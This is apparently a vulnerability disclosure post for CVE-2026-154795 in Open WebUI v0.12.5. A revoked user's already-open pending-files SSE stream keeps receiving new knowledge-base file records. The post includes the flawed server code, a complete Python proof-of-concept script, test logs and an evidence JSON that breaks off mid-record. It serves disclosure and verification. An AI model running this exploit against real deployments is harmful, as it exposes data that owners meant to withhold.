---
title: 'CVE-2026-154795 PoC: Revoked users keep receiving knowledge base file records via an open pending-files stream'
description: Step-by-step PoC for CVE-2026-154795 where a revoked user's open knowledge-base pending-files SSE connection keeps receiving records for files uploaded after revocation.
date: 2026-12-18
last_modified_at: 2026-12-18
categories:
- POC
tags:
- Vulnerability Analysis
- CVE-2026-154795
- Open WebUI
author: Nab6eel
layout: post
icon: /assets/img/posts/poc-154795-pending-files-stream/openwebui-logo.png
related_cve: CVE-2026-154795
---

### Summary

Open WebUI v0.12.5 contains an authorization flaw in the knowledge-base pending-file Server-Sent Events (SSE) endpoint, /api/v1/knowledge/{id}/files/pending?stream=true.

The endpoint validates knowledge-base read permissions when the SSE connection is established but does not revalidate them during subsequent polling. Consequently, an authenticated user who previously had read access can continue receiving newly uploaded pending-file records after an administrator revokes their permissions.

### Details

#### Affected component

Product: Open WebUI
Confirmed affected version: v0.12.5
Endpoint: GET /api/v1/knowledge/{id}/files/pending?stream=true
Source: backend/open_webui/routers/knowledge.py
Functions: get_pending_knowledge_files() and its nested event_stream()

#### Root cause

The endpoint checks whether the authenticated user is an administrator, the knowledge-base owner, or a user with an active read grant before establishing the SSE response.

However, this authorization check is performed only once, before the long-lived stream begins.

The nested event_stream() function continues retrieving pending files without revalidating the user's permissions:

async def event_stream(knowledge_id: str):
    MAX_POLL_DURATION = 3600
    for _ in range(MAX_POLL_DURATION // 3):
        pending = await Files.get_pending_files_for_knowledge(knowledge_id)
        data = [f.model_dump() for f in pending]
        yield f'data: {JSONCodec.dumps(data)}\n\n'
        if len(pending) == 0:
            break
        await asyncio.sleep(3)
The stream polls approximately every three seconds, for up to 1,200 iterations.

The file retrieval method does not independently validate the requesting user's authorization. It selects pending or processing files associated with the specified knowledge base and returns their serialized file models.

#### Security boundary violation

A knowledge-base owner can revoke a collaborator's read permission. After revocation, that collaborator should no longer receive knowledge-base file information.

Instead, an SSE connection established before revocation retains the ability to retrieve pending-file records.

The distinction is observable:

The collaborator opens the stream while authorized.
The administrator removes the collaborator's read grant.
A fresh request by the collaborator is denied.
The existing SSE connection remains active.
New files uploaded after revocation appear in the old connection's responses.
This is an authorization enforcement failure across a long-lived connection.

#### Duration and exploitation conditions

The stream has a maximum polling duration of one hour from connection establishment. It can terminate earlier when no pending files remain.

Disclosure of a particular newly uploaded file is timing-dependent because the file must still match the pending-file query during a polling iteration.

### Proof of concept

Accounts: One administrator and one regular user (JAM)

Test setup: Isolated knowledge base created specifically for the PoC

Authorization requirement: The regular user initially has valid read permission on the knowledge base

#### Reproduction Steps

1. Prepare two authenticated sessions

Log in to Open WebUI as an administrator and a regular user. Save their session cookies in separate curl-compatible cookie files.

2. Execute the PoC

Run the attached sse_poc.py script:

```bash
python3 sse_poc.py \
  --base-url http://chat.openwebui.local \
  --admin-cookie /tmp/admin_cookies.txt \
  --target-cookie /tmp/jam_cookies.txt \
  --target-user-id <target-user-uuid> \
  --initial-files 4 \
  --rapid-files 10 \
  --file-size 50000 \
  --revoke-delay 5 \
  --rapid-interval 0.2 \
  --monitor-duration 45 \
  --save-leaked \
  --report evidence.json
```
```python
#!/usr/bin/env python3
"""Open WebUI v0.12.5 knowledge-base SSE authorization regression PoC.
The script creates its own test knowledge base and synthetic files.
Requirements: Python >=3.9, curl in PATH, two Netscape-format cookie jars.

The definitive condition is:
  (1) target's fresh non-stream request succeeds before revocation;
  (2) initial SSE request is HTTP 200 and receives pending-file data;
  (3) administrator's access-revocation request returns HTTP 2xx;
  (4) target's fresh request returns HTTP 400 or 403 after revocation;
  (5) target's *original* SSE connection receives the full ID of a file
      uploaded by admin *after* revocation.

Exit 0: confirmed post-revocation disclosure.
Exit 1: no disclosure observed (can be timing dependent) or validation error.
"""

from __future__ import annotations

import argparse
import dataclasses
import datetime as dt
import json
import os
import re
import shutil
import subprocess
import sys
import threading
import time
from concurrent.futures import ThreadPoolExecutor, as_completed
from pathlib import Path
from typing import Any


HTTP_STATUS = re.compile(r'^HTTP/\S+\s+(\d{3})(?:\s|$)')


def timestamp() -> str:
    return dt.datetime.now(dt.timezone.utc).isoformat(timespec='milliseconds')


def log(level: str, message: str) -> None:
    print(f'[{timestamp()}] [{level}] {message}', flush=True)


class PoCError(RuntimeError):
    pass


@dataclasses.dataclass
class Response:
    status: int
    body: str

    def data(self) -> Any:
        try:
            return json.loads(self.body)
        except json.JSONDecodeError as exc:
            raise PoCError(f'Expected JSON from HTTP {self.status}: {self.body[:150]!r}') from exc


def request(base: str, jar: Path, method: str, path: str, *, payload: dict | None = None,
            timeout: int = 45) -> Response:
    cmd = ['curl', '--silent', '--show-error', '--max-time', str(timeout),
           '--cookie', str(jar), '--request', method, '--write-out', '\n%{http_code}',
           f'{base}{path}']
    if payload is not None:
        cmd += ['--header', 'Content-Type: application/json',
                '--data', json.dumps(payload, separators=(',', ':'))]
    p = subprocess.run(cmd, text=True, capture_output=True, timeout=timeout + 5)
    if p.returncode != 0:
        raise PoCError(f'curl failed ({p.returncode}) on {path}: {p.stderr[:200]}')
    try:
        body, status_text = p.stdout.rsplit('\n', 1)
        status = int(status_text)
    except (ValueError, TypeError) as exc:
        raise PoCError(f'Could not decode HTTP status for {path}: {p.stdout[-100:]}') from exc
    return Response(status, body)


def require_2xx(response: Response, operation: str) -> Any:
    if not 200 <= response.status < 300:
        raise PoCError(f'{operation}: unexpected HTTP {response.status}: {response.body[:200]}')
    return response.data()


def upload_file(base: str, jar: Path, kb_id: str, marker: str, file_size: int) -> str:
    content = marker + '\n' + 'x' * max(1, file_size - len(marker) - 1)
    # Keep the multipart field and filename consistent with the user's tested PoC.
    cmd = ['curl', '--silent', '--show-error', '--max-time', '90',
           '--cookie', str(jar), '--request', 'POST',
           '--form', 'file=@-;filename=kb-poc.txt;type=text/plain',
           '--form', f'metadata={json.dumps({"knowledge_id": kb_id})}',
           '--write-out', '\n%{http_code}', f'{base}/api/v1/files/']
    p = subprocess.run(cmd, input=content, text=True, capture_output=True, timeout=95)
    if p.returncode != 0:
        raise PoCError(f'File upload failed: curl {p.returncode}: {p.stderr[:200]}')
    try:
        body, status_text = p.stdout.rsplit('\n', 1)
        status = int(status_text)
    except ValueError as exc:
        raise PoCError(f'File upload has invalid HTTP status: {p.stdout[-100:]}') from exc
    data = require_2xx(Response(status, body), 'Upload file')
    file_id = data.get('id')
    if not isinstance(file_id, str) or not file_id:
        raise PoCError(f'File upload returned no ID: {body[:150]}')
    return file_id


class StreamReader:
    """Reads one persistent SSE connection. Never reconnects silently."""

    def __init__(self, base: str, jar: Path, kb_id: str):
        self.base, self.jar, self.kb_id = base, jar, kb_id
        self.proc: subprocess.Popen | None = None
        self.thread: threading.Thread | None = None
        self.ready = threading.Event()
        self.seen_pending = threading.Event()
        self.stopped = threading.Event()
        self.error: str | None = None
        self.status: int | None = None
        self.content_type: str | None = None
        self.events: list[dict] = []
        self.synthetic_content: dict[str, str] = {}
        self.lock = threading.Lock()

    def start(self) -> None:
        url = f'{self.base}/api/v1/knowledge/{self.kb_id}/files/pending?stream=true'
        # -i lets us require HTTP 200 and text/event-stream before saying connected.
        self.proc = subprocess.Popen(
            ['curl', '--silent', '--show-error', '--no-buffer', '--include',
             '--max-time', '240', '--cookie', str(self.jar), url],
            stdout=subprocess.PIPE, stderr=subprocess.DEVNULL, text=True,
            bufsize=1,
        )
        self.thread = threading.Thread(target=self._consume, daemon=True)
        self.thread.start()

    def _consume(self) -> None:
        try:
            assert self.proc and self.proc.stdout
            in_headers = True
            for raw in self.proc.stdout:
                line = raw.rstrip('\r\n')
                if in_headers:
                    match = HTTP_STATUS.match(line)
                    if match:
                        self.status = int(match.group(1))
                        self.content_type = None
                        continue
                    if line.lower().startswith('content-type:'):
                        self.content_type = line.partition(':')[2].strip().lower()
                    if line == '':
                        # For an interim response, another HTTP/ line follows.
                        if self.status is not None and 100 <= self.status < 200:
                            self.status = None
                            continue
                        if self.status != 200:
                            self.error = f'SSE returned HTTP {self.status}'
                            self.ready.set()
                            break
                        if not self.content_type or 'text/event-stream' not in self.content_type:
                            self.error = f'Unexpected SSE Content-Type: {self.content_type}'
                            self.ready.set()
                            break
                        in_headers = False
                        self.ready.set()
                    continue
                if not line.startswith('data:'):
                    continue
                try:
                    files = json.loads(line[5:].strip())
                except json.JSONDecodeError:
                    continue
                if not isinstance(files, list):
                    continue
                when = timestamp()
                # Store only the minimum evidence, not arbitrary document text.
                records = []
                for f in files:
                    if not isinstance(f, dict):
                        continue
                    body = f.get('data')
                    content = body.get('content') if isinstance(body, dict) else None
                    marker = re.match(r'^POST-REVOCATION-\d+\n', content) if isinstance(content, str) else None
                    if marker and isinstance(f.get('id'), str):
                        with self.lock:
                            self.synthetic_content.setdefault(f['id'], content)
                    records.append({
                        'id': f.get('id'),
                        'status': body.get('status') if isinstance(body, dict) else None,
                        'has_content': isinstance(content, str) and bool(content),
                        'content_length': len(content) if isinstance(content, str) else None,
                        'synthetic_content_marker': marker.group().strip() if marker else None,
                    })
                with self.lock:
                    self.events.append({'time': when, 'records': records})
                if records:
                    self.seen_pending.set()
        except Exception as exc:
            self.error = repr(exc)
            self.ready.set()
        finally:
            self.stopped.set()
            self.ready.set()

    def close(self) -> None:
        if self.proc and self.proc.poll() is None:
            self.proc.terminate()
            try:
                self.proc.wait(timeout=3)
            except subprocess.TimeoutExpired:
                self.proc.kill()
                self.proc.wait(timeout=3)
        if self.thread:
            self.thread.join(timeout=4)


def as_dt(s: str) -> dt.datetime:
    return dt.datetime.fromisoformat(s)


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    parser.add_argument('--base-url', required=True, help='Your controlled Open WebUI deployment URL')
    parser.add_argument('--admin-cookie', required=True, type=Path, help='Netscape cookie jar for KB owner/admin')
    parser.add_argument('--target-cookie', required=True, type=Path, help='Netscape cookie jar for regular user')
    parser.add_argument('--target-user-id', required=True, help='UUID of target user')
    parser.add_argument('--initial-files', type=int, default=4)
    parser.add_argument('--rapid-files', type=int, default=10)
    parser.add_argument('--file-size', type=int, default=50000, help='Synthetic file size in characters')
    parser.add_argument('--revoke-delay', type=float, default=5.0)
    parser.add_argument('--rapid-interval', type=float, default=0.2)
    parser.add_argument('--monitor-duration', type=float, default=45.0)
    parser.add_argument('--report', type=Path, default=Path('kb_sse_poc_evidence.json'))
    parser.add_argument('--save-leaked', action='store_true', help='Save only matching synthetic PoC text content')
    parser.add_argument('--save-dir', type=Path, default=Path('kb_poc_leaked_text'))
    parser.add_argument('--max-save', type=int, default=10)
    args = parser.parse_args()

    base = args.base_url.rstrip('/')
    for jar in (args.admin_cookie, args.target_cookie):
        if not jar.expanduser().is_file():
            parser.error(f'Cookie file not found: {jar}')
    if args.admin_cookie.resolve() == args.target_cookie.resolve():
        parser.error('Admin and target cookies must come from different accounts')
    if any((args.initial_files < 1, args.rapid_files < 1, args.file_size < 1000,
            args.revoke_delay < 0, args.rapid_interval < 0, args.monitor_duration <= 0, args.max_save < 0)):
        parser.error('Invalid file count, file size, or time argument')
    if not shutil.which('curl'):
        parser.error('curl must be installed')

    admin = args.admin_cookie.expanduser()
    target = args.target_cookie.expanduser()
    stream: StreamReader | None = None
    evidence: dict[str, Any] = {'target': base, 'started_utc': timestamp(), 'result': 'inconclusive'}

    try:
        kb = require_2xx(request(base, admin, 'POST', '/api/v1/knowledge/create', payload={
            'name': 'SSE revocation PoC', 'description': 'Synthetic test files only', 'access_grants': [],
        }), 'Create knowledge base')
        kb_id = kb['id']
        evidence['knowledge_id'] = kb_id
        log('INFO', f'Created isolated test KB {kb_id}')

        granted = require_2xx(request(base, admin, 'POST',
            f'/api/v1/knowledge/{kb_id}/access/update', payload={'access_grants': [{
                'principal_type': 'user', 'principal_id': args.target_user_id, 'permission': 'read',
            }]}), 'Grant target read access')
        evidence['grant_response_count'] = len(granted.get('access_grants', [])) if isinstance(granted, dict) else None
        pre = request(base, target, 'GET', f'/api/v1/knowledge/{kb_id}/files/pending')
        evidence['fresh_http_before'] = pre.status
        if pre.status != 200:
            raise PoCError(f'Target could not read test KB before revocation (HTTP {pre.status})')
        log('OK', 'Target fresh request authorized before revocation: HTTP 200')

        log('INFO', f'Uploading {args.initial_files} initial synthetic files')
        # Parallel uploads help retain pending files while the SSE connection opens.
        with ThreadPoolExecutor(max_workers=min(8, args.initial_files)) as pool:
            futures = [pool.submit(upload_file, base, admin, kb_id, f'INITIAL-{i}', args.file_size)
                       for i in range(args.initial_files)]
            initial_ids = [f.result() for f in as_completed(futures)]
        evidence['initial_ids'] = initial_ids

        stream = StreamReader(base, target, kb_id)
        stream.start()
        if not stream.ready.wait(timeout=12):
            raise PoCError('Timed out waiting for SSE HTTP response headers')
        if stream.error:
            raise PoCError(stream.error)
        evidence['stream_http'] = stream.status
        evidence['stream_content_type'] = stream.content_type
        log('OK', f'Original SSE connection verified HTTP {stream.status} ({stream.content_type})')
        if not stream.seen_pending.wait(timeout=25):
            raise PoCError('No pending-file events before revocation; increase --file-size or --initial-files')
        if stream.stopped.is_set():
            raise PoCError('SSE already terminated before revocation; increase pending-file processing time')
        if args.revoke_delay:
            time.sleep(args.revoke_delay)
        if stream.stopped.is_set():
            raise PoCError('SSE terminated before revocation; no active stream to test')

        revoke = request(base, admin, 'POST', f'/api/v1/knowledge/{kb_id}/access/update',
                         payload={'access_grants': []})
        revoked_at = timestamp()  # Recorded after HTTP response completed.
        evidence['revocation_http'] = revoke.status
        evidence['revoked_at_utc'] = revoked_at
        if not 200 <= revoke.status < 300:
            raise PoCError(f'Revocation failed HTTP {revoke.status}: {revoke.body[:150]}')
        log('OK', f'Grant removal completed: HTTP {revoke.status} at {revoked_at}')

        fresh = request(base, target, 'GET', f'/api/v1/knowledge/{kb_id}/files/pending')
        evidence['fresh_http_after'] = fresh.status
        if fresh.status not in (400, 403):
            raise PoCError(f'Revoked user not demonstrably denied: fresh HTTP {fresh.status}')
        log('OK', f'Fresh target request DENIED after revocation: HTTP {fresh.status}')

        new_uploads = []
        for i in range(args.rapid_files):
            fid = upload_file(base, admin, kb_id, f'POST-REVOCATION-{i}', args.file_size)
            uploaded_at = timestamp()  # After the successful upload response.
            new_uploads.append({'id': fid, 'upload_completed_at_utc': uploaded_at})
            log('INFO', f'Post-revocation file {i + 1}/{args.rapid_files}: {fid[:8]}')
            if i != args.rapid_files - 1:
                time.sleep(args.rapid_interval)
        evidence['post_revocation_uploads'] = new_uploads

        log('INFO', f'Monitoring the original stream for {args.monitor_duration:g}s')
        time.sleep(args.monitor_duration)

        with stream.lock:
            events = list(stream.events)
            synthetic_content = dict(stream.synthetic_content)
        uploaded_by_id = {f['id']: f for f in new_uploads}
        matches = []
        for ev in events:
            for f in ev['records']:
                fid = f['id']
                if fid in uploaded_by_id and as_dt(ev['time']) >= as_dt(revoked_at):
                    # Full ID match and event after the actual upload completion time.
                    if as_dt(ev['time']) >= as_dt(uploaded_by_id[fid]['upload_completed_at_utc']):
                        matches.append({'first_party_file_id': fid, 'received_at_utc': ev['time'],
                                        'seconds_since_revoke': round((as_dt(ev['time'])-as_dt(revoked_at)).total_seconds(), 3),
                                        'status': f['status'], 'has_content': f['has_content'],
                                        'content_length': f['content_length'],
                                        'synthetic_content_marker': f['synthetic_content_marker']})
        unique = sorted({m['first_party_file_id'] for m in matches})
        evidence['sse_data_events'] = len(events)
        evidence['matched_record_occurrences'] = len(matches)
        evidence['distinct_new_file_ids_received'] = unique
        evidence['matched_events'] = matches
        evidence['original_stream_ended'] = stream.stopped.is_set()
        evidence['synthetic_content_proven_for_ids'] = sorted({m['first_party_file_id'] for m in matches if m['synthetic_content_marker']})
        if args.save_leaked and unique:
            args.save_dir.mkdir(parents=True, exist_ok=True)
            saved = []
            for fid in unique[:args.max_save]:
                content = synthetic_content.get(fid)
                if content and re.match(r'^POST-REVOCATION-\d+\n', content):
                    outfile = args.save_dir / f'{fid}.txt'
                    # Only locally generated synthetic text; never download other users' files.
                    outfile.write_text(content, encoding='utf-8')
                    try:
                        outfile.chmod(0o600)
                    except OSError:
                        pass
                    saved.append(str(outfile))
            evidence['synthetic_text_files_saved'] = saved
        evidence['result'] = 'confirmed' if matches else 'not_observed'
        evidence['finished_utc'] = timestamp()

        log('INFO', f'SSE data events: {len(events)}')
        log('INFO', f'Post-revocation record occurrences: {len(matches)}')
        log('INFO', f'Distinct new files exposed: {len(unique)}/{len(new_uploads)}')
        if matches:
            first = min(matches, key=lambda x: x['received_at_utc'])
            last = max(matches, key=lambda x: x['received_at_utc'])
            log('LEAK', f'First matched file: {first["first_party_file_id"]} +{first["seconds_since_revoke"]:.3f}s')
            log('LEAK', f'Last matched file: {last["first_party_file_id"]} +{last["seconds_since_revoke"]:.3f}s')
            log('OK', 'CONFIRMED: old SSE stream disclosed new file records after fresh access was denied')
            return 0
        log('WARN', 'No disclosure captured in this attempt; stream timing may differ')
        return 1
    except (PoCError, KeyError, subprocess.TimeoutExpired) as exc:
        evidence['result'] = 'inconclusive'
        evidence['error'] = str(exc)
        log('ERROR', str(exc))
        return 1
    finally:
        if stream:
            stream.close()
        try:
            args.report.parent.mkdir(parents=True, exist_ok=True)
            args.report.write_text(json.dumps(evidence, indent=2) + '\n', encoding='utf-8')
            log('INFO', f'Saved minimal JSON evidence: {args.report}')
        except OSError as exc:
            log('ERROR', f'Could not save evidence: {exc}')
        if evidence.get('knowledge_id'):
            log('INFO', f'Test KB remains for manual cleanup: {evidence["knowledge_id"]}')


if __name__ == '__main__':
    sys.exit(main())
```

#### Replace the base URL, cookie paths, and target user UUID with values from the test environment.

3. Initial authorization and stream establishment

The script automatically:

Creates an isolated knowledge base using the administrator's session.
Grants read access to the regular user.
Verifies the regular user can access the pending-files endpoint (HTTP 200).
Uploads four initial synthetic files to establish pending-file activity.
Opens an SSE connection using the regular user's session.
Verifies the SSE response is HTTP 200 with the text/event-stream content type.
4. Revoke the user's permission

The administrator removes the regular user's knowledge-base access:

POST /api/v1/knowledge/{id}/access/update
Content-Type: application/json

{"access_grants":[]}
The script verifies that this request succeeds with HTTP 200.

Immediately afterward, it makes a new request to the pending-files endpoint using the revoked user's session.

The fresh request is rejected with HTTP 400, confirming that the user's permission has been revoked.

5. Upload new files after revocation

The administrator uploads 10 additional synthetic files to the same knowledge base.

These files did not exist when the original SSE connection was established and are uploaded only after revocation has been confirmed.

6. Observe the original SSE connection

The script continues monitoring the previously authorized SSE connection.

It parses the SSE JSON payloads and matches complete file UUIDs against the 10 post-revocation uploads.

Despite the user's fresh request being denied, the original SSE connection continues returning records for the newly uploaded files.

#### Actual Test Results

Execution timestamp: October 30, 2026 (UTC)

[21:55:20.696] Created isolated test KB:
               0957b27e-4ede-410a-a11c-988a96e3e92d

[21:55:20.808] Target authorized before revocation: HTTP 200

[21:55:20.808] Uploading 4 initial synthetic files

[21:55:21.917] Original SSE verified:
               HTTP 200 (text/event-stream; charset=utf-8)

[21:55:27.108] Grant removal completed: HTTP 200

[21:55:27.242] Fresh target request DENIED: HTTP 400

[21:55:27.364] Post-revocation uploads begin

[21:55:38.765] All 10 post-revocation uploads completed
Observed SSE disclosure:

SSE data events:                 13
Post-revocation record matches: 63
Distinct new files exposed:     10 / 10

First matched file:
12473f12-c50a-4c63-9827-639fe7264b7e
+1.001 seconds after revocation

Last matched file:
89862a04-7d87-4a3c-8f82-d50cb42d6c8c
+29.222 seconds after revocation
Final PoC output:

[OK] CONFIRMED:
Old SSE stream disclosed new file records
after fresh access was denied.

[INFO] Saved minimal JSON evidence: evidence.json

#### Verification Summary

Verification	Observed Result
Initial read authorization	HTTP 200
Original SSE connection	HTTP 200, text/event-stream
Administrator's revocation request	HTTP 200
Revoked user's fresh request	HTTP 400
Files uploaded after revocation	10
Distinct new files exposed	10/10
SSE data events observed	13
Individual post-revocation record occurrences	63
First matching disclosure	1.001 seconds after revocation
Latest matching disclosure	29.222 seconds after revocation
Expected Behavior
After a knowledge-base owner's successful permission revocation, the revoked user should no longer receive protected knowledge-base information through either new requests or existing SSE connections.

Actual Behavior
New requests from the revoked user are correctly rejected with HTTP 400. However, the SSE connection established before revocation continues polling and returning records associated with newly uploaded files.

All 10 files uploaded after revocation were observed in the existing SSE stream during this test.

Root Cause
The endpoint performs authorization only before establishing the SSE response. The nested event_stream() function subsequently calls Files.get_pending_files_for_knowledge() approximately every three seconds without revalidating the user's current knowledge-base permissions.

The stream can run for up to one hour from connection establishment, subject to early termination when no pending files remain.

#### Conclusion

The PoC demonstrates a reproducible post-revocation authorization failure in Open WebUI v0.12.5.

The revoked user's new HTTP requests are denied, while their previously established SSE connection continues disclosing newly uploaded pending-file records.

#### evidance.json

$ cat evidence.json   
```json
{
  "target": "http://chat.openwebui.local",
  "started_utc": "2026-10-30T21:55:20.401+00:00",
  "result": "confirmed",
  "knowledge_id": "0957b27e-4ede-410a-a11c-988a96e3e92d",
  "grant_response_count": 1,
  "fresh_http_before": 200,
  "initial_ids": [
    "7d985566-aafb-41c2-a507-7fbafc500698",
    "ca326105-56ac-4bc1-bc96-d693c32d9cbd",
    "9d6f76d2-fa7e-4ae5-8aa4-25f1e55f0a26",
    "88453e3f-2ebe-4629-aa07-fa2018d23be3"
  ],
  "stream_http": 200,
  "stream_content_type": "text/event-stream; charset=utf-8",
  "revocation_http": 200,
  "revoked_at_utc": "2026-10-30T21:55:27.108+00:00",
  "fresh_http_after": 400,
  "post_revocation_uploads": [
    {
      "id": "12473f12-c50a-4c63-9827-639fe7264b7e",
      "upload_completed_at_utc": "2026-10-30T21:55:27.364+00:00"
    },
    {
      "id": "61474c57-c190-4ebe-9bda-1d7d375ba9ac",
      "upload_completed_at_utc": "2026-10-30T21:55:27.761+00:00"
    },
    {
      "id": "ab8a08af-aa27-4a6f-94e4-af0d39f3c28a",
      "upload_completed_at_utc": "2026-10-30T21:55:29.955+00:00"
    },
    {
      "id": "d9376327-f034-484f-9d6c-8111286a4da8",
      "upload_completed_at_utc": "2026-10-30T21:55:30.915+00:00"
    },
    {
      "id": "8e470bf9-469f-43ee-808d-b26a1fc772a3",
      "upload_completed_at_utc": "2026-10-30T21:55:32.816+00:00"
    },
    {
      "id": "3c797041-f057-472b-a11c-32b94364b964",
      "upload_completed_at_utc": "2026-10-30T21:55:33.375+00:00"
    },
    {
      "id": "c31b6d17-a0bb-4fd2-91e5-d92edb7199b5",
      "upload_completed_at_utc": "2026-10-30T21:55:33.834+00:00"
    },
    {
      "id": "39bb9cd3-e58c-40ea-8ea3-81150e389a9a",
      "upload_completed_at_utc": "2026-10-30T21:55:34.430+00:00"
    },
    {
      "id": "360f5112-194e-4b9c-934e-8156c4adc960",
      "upload_completed_at_utc": "2026-10-30T21:55:35.428+00:00"
    },
    {
      "id": "89862a04-7d87-4a3c-8f82-d50cb42d6c8c",
      "upload_completed_at_utc": "2026-10-30T21:55:38.765+00:00"
    }
  ],
  "sse_data_events": 13,
  "matched_record_occurrences": 63,
  "distinct_new_file_ids_received": [
    "12473f12-c50a-4c63-9827-639fe7264b7e",
    "360f5112-194e-4b9c-934e-8156c4adc960",
    "39bb9cd3-e58c-40ea-8ea3-81150e389a9a",
    "3c797041-f057-472b-a11c-32b94364b964",
    "61474c57-c190-4ebe-9bda-1d7d375ba9ac",
    "89862a04-7d87-4a3c-8f82-d50cb42d6c8c",
    "8e470bf9-469f-43ee-808d-b26a1fc772a3",
    "ab8a08af-aa27-4a6f-94e4-af0d39f3c28a",
    "c31b6d17-a0bb-4fd2-91e5-d92edb7199b5",
    "d9376327-f034-484f-9d6c-8111286a4da8"
  ],
  "matched_events": [
    {
      "first_party_file_id": "12473f12-c50a-4c63-9827-639fe7264b7e",
      "received_at_utc": "2026-10-30T21:55:28.109+00:00",
      "seconds_since_revoke": 1.001,
      "status": "processing",
      "has_content": true,
      "content_length": 50000,
      "synthetic_content_marker": "POST-REVOCATION-0"
    },
    {
      "first_party_file_id": "61474c57-c190-4ebe-9bda-1d7d375ba9ac",
      "received_at_utc": "2026-10-30T21:55:28.109+00:00",
      "seconds_since_revoke": 1.001,
      "status": "processing",
      "has_content": true,
      "content_length": 50000,
      "synthetic_content_marker": "POST-REVOCATION-1"
    },
    {
      "first_party_file_id": "ab8a08af-aa27-4a6f-94e4-af0d39f3c28a",
      "received_at_utc": "2026-10-30T21:55:31.159+00:00",
      "seconds_since_revoke": 4.051,
      "status": "processing",
      "has_content": true,
      "content_length": 50000,
      "synthetic_content_marker": "POST-REVOCATION-2"
    },
    {
      "first_party_file_id": "d9376327-f034-484f-9d6c-8111286a4da8",
      "received_at_utc": "2026-10-30T21:55:31.159+00:00",
      "seconds_since_revoke": 4.051,
      "status": "processing",
      "has_content": true,
      "content_length": 50000,
      "synthetic_content_marker": "POST-REVOCATION-3"
    },
    {
      "first_party_file_id": "12473f12-c50a-4c63-9827-639fe7264b7e",
      "received_at_utc": "2026-10-30T21:55:31.159+00:00",
      "seconds_since_revoke": 4.051,
      "status": "processing",
      "has_content": true,
      "content_length": 50000,
      "synthetic_content_marker": "POST-REVOCATION-0"
    },
    {
      "first_party_file_id": "61474c57-c190-4ebe-9bda-1d7d375ba9ac",
      "received_at_utc": "2026-10-30T21:55:31.159+00:00",
      "seconds_since_revoke": 4.051,
      "status": "processing",
      "has_content": true,
      "content_length": 50000,
      "synthetic_content_marker": "POST-REVOCATION-1"
    },
    {
      "first_party_file_id": "3c797041-f057-472b-a11c-32b94364b964",
      "received_at_utc": "2026-10-30T21:55:34.310+00:00",
      "seconds_since_revoke": 7.202,
      "status": "processing",
      "has_content": true,
      "content_length": 50000,
      "synthetic_content_marker": "POST-REVOCATION-5"
    },
    {
      "first_party_file_id": "c31b6d17-a0bb-4fd2-91e5-d92edb7199b5",
      "received_at_utc": "2026-10-30T21:55:34.310+00:00",
      "seconds_since_revoke": 7.202,
      "status": "processing",
      "has_content": false,
      "content_length": null,
      "synthetic_content_marker": null
    },
    {
      "first_party_file_id": "8e470bf9-469f-43ee-808d-b26a1fc772a3",
      "received_at_utc": "2026-10-30T21:55:34.310+00:00",
      "seconds_since_revoke": 7.202,
      "status": "processing",
      "has_content": true,
      "content_length": 50000,
      "synthetic_content_marker": "POST-REVOCATION-4"
    },
    {
      "first_party_file_id": "ab8a08af-aa27-4a6f-94e4-af0d39f3c28a",
      "received_at_utc": "2026-10-30T21:55:34.310+00:00",
      "seconds_since_revoke": 7.202,
      "status": "processing",
      "has_content": true,
      "content_length": 50000,
      "synthetic_content_marker": "POST-REVOCATION-2"
    },
    {
      "first_party_file_id": "d9376327-f034-484f-9d6c-8111286a4da8",
      "received_at_utc": "2026-10-30T21:55:34.310+00:00",
      "seconds_since_revoke": 7.202,
      "status": "processing",
      "has_content": true,
      "content_length": 50000,
      "synthetic_content_marker": "POST-REVOCATION-3"
    },
    {
      "first_party_file_id": "12473f12-c50a-4c63-9827-639fe7264b7e",
      "received_at_utc": "2026-10-30T21:55:34.310+00:00",
      "seconds_since_revoke": 7.202,
      "status": "processing",
      "has_content": true,
      "content_length": 50000,
      "synthetic_content_marker": "POST-REVOCATION-0"
    },
    {
      "first_party_file_id": "61474c57-c190-4ebe-9bda-1d7d375ba9ac",
      "received_at_utc": "2026-10-30T21:55:34.310+00:00",
      "seconds_since_revoke": 7.202,
      "status": "processing",
      "has_content": true,
      "content_length": 50000,
      "synthetic_content_marker": "POST-REVOCATION-1"
    },
    {
      "first_party_file_id": "360f5112-194e-4b9c-934e-8156c4adc960",
      "received_at_utc": "2026-10-30T21:55:37.366+00:00",
      "seconds_since_revoke": 10.258,
      "status": "processing",
      "has_content": false,
      "content_length": null,
      "synthetic_content_marker": null
    },
    {
      "first_party_file_id": "39bb9cd3-e58c-40ea-8ea3-81150e389a9a",
      "received_at_utc": "2026-10-30T21:55:37.366+00:00",
      "seconds_since_revoke": 10.258,
      "status": "processing",
      "has_content": true,
      "content_length": 50000,
      "synthetic_content_marker": "POST-REVOCATION-7"
    },
    {
      "first_party_file_id": "3c797041-f057-472b-a11c-32b94364b964",
      "received_at_utc": "2026-10-30T21:55:37.366+00:00",
      "seconds_since_revoke": 10.258,
      "status": "processing",
      "has_content": true,
      "content_length": 50000,
      "synthetic_content_marker": "POST-REVOCATION-5"
    },
    {
      "first_party_file_id": "c31b6d17-a0bb-4fd2-91e5-d92edb7199b5",
      "received_at_utc": "2026-10-30T21:55:37.366+00:00",
      "seconds_since_revoke": 10.258,
      "status": "processing",
      "has_content": true,
      "content_length": 50000,
      "synthetic_content_marker": "POST-REVOCATION-6"
    },
    {
      "first_party_file_id": "8e470bf9-469f-43ee-808d-b26a1fc772a3",
      "received_at_utc": "2026-10-30T21:55:37.366+00:00",
      "seconds_since_revoke": 10.258,
      "status": "processing",
      "has_content": true,
      "content_length": 50000,
      "synthetic_content_marker": "POST-REVOCATION-4"
    },
    {
      "first_party_file_id": "ab8a08af-aa27-4a6f-94e4-af0d39f3c28a",
      "received_at_utc": "2026-10-30T21:55:37.366+00:00",
      "seconds_since_revoke": 10.258,
      "status": "processing",
      "has_content": true,
      "content_length": 50000,
      "synthetic_content_marker": "POST-REVOCATION-2"
    },
    {
      "first_party_file_id": "d9376327-f034-484f-9d6c-8111286a4da8",
      "received_at_utc": "2026-10-30T21:55:37.366+00:00",
      "seconds_since_revoke": 10.258,
      "status": "processing",
      "has_content": true,
      "content_length": 50000,
      "synthetic_content_marker": "POST-REVOCATION-3"
    },
    {
      "first_party_file_id": "12473f12-c50a-4c63-9827-639fe7264b7e",
      "received_at_utc": "2026-10-30T21:55:37.366+00:00",
      "seconds_since_revoke": 10.258,
      "status": "processing",
      "has_content": true,
      "content_length": 50000,
      "synthetic_content_marker": "POST-REVOCATION-0"
    },
    {
      "first_party_file_id": "61474c57-c190-4ebe-9bda-1d7d375ba9ac",
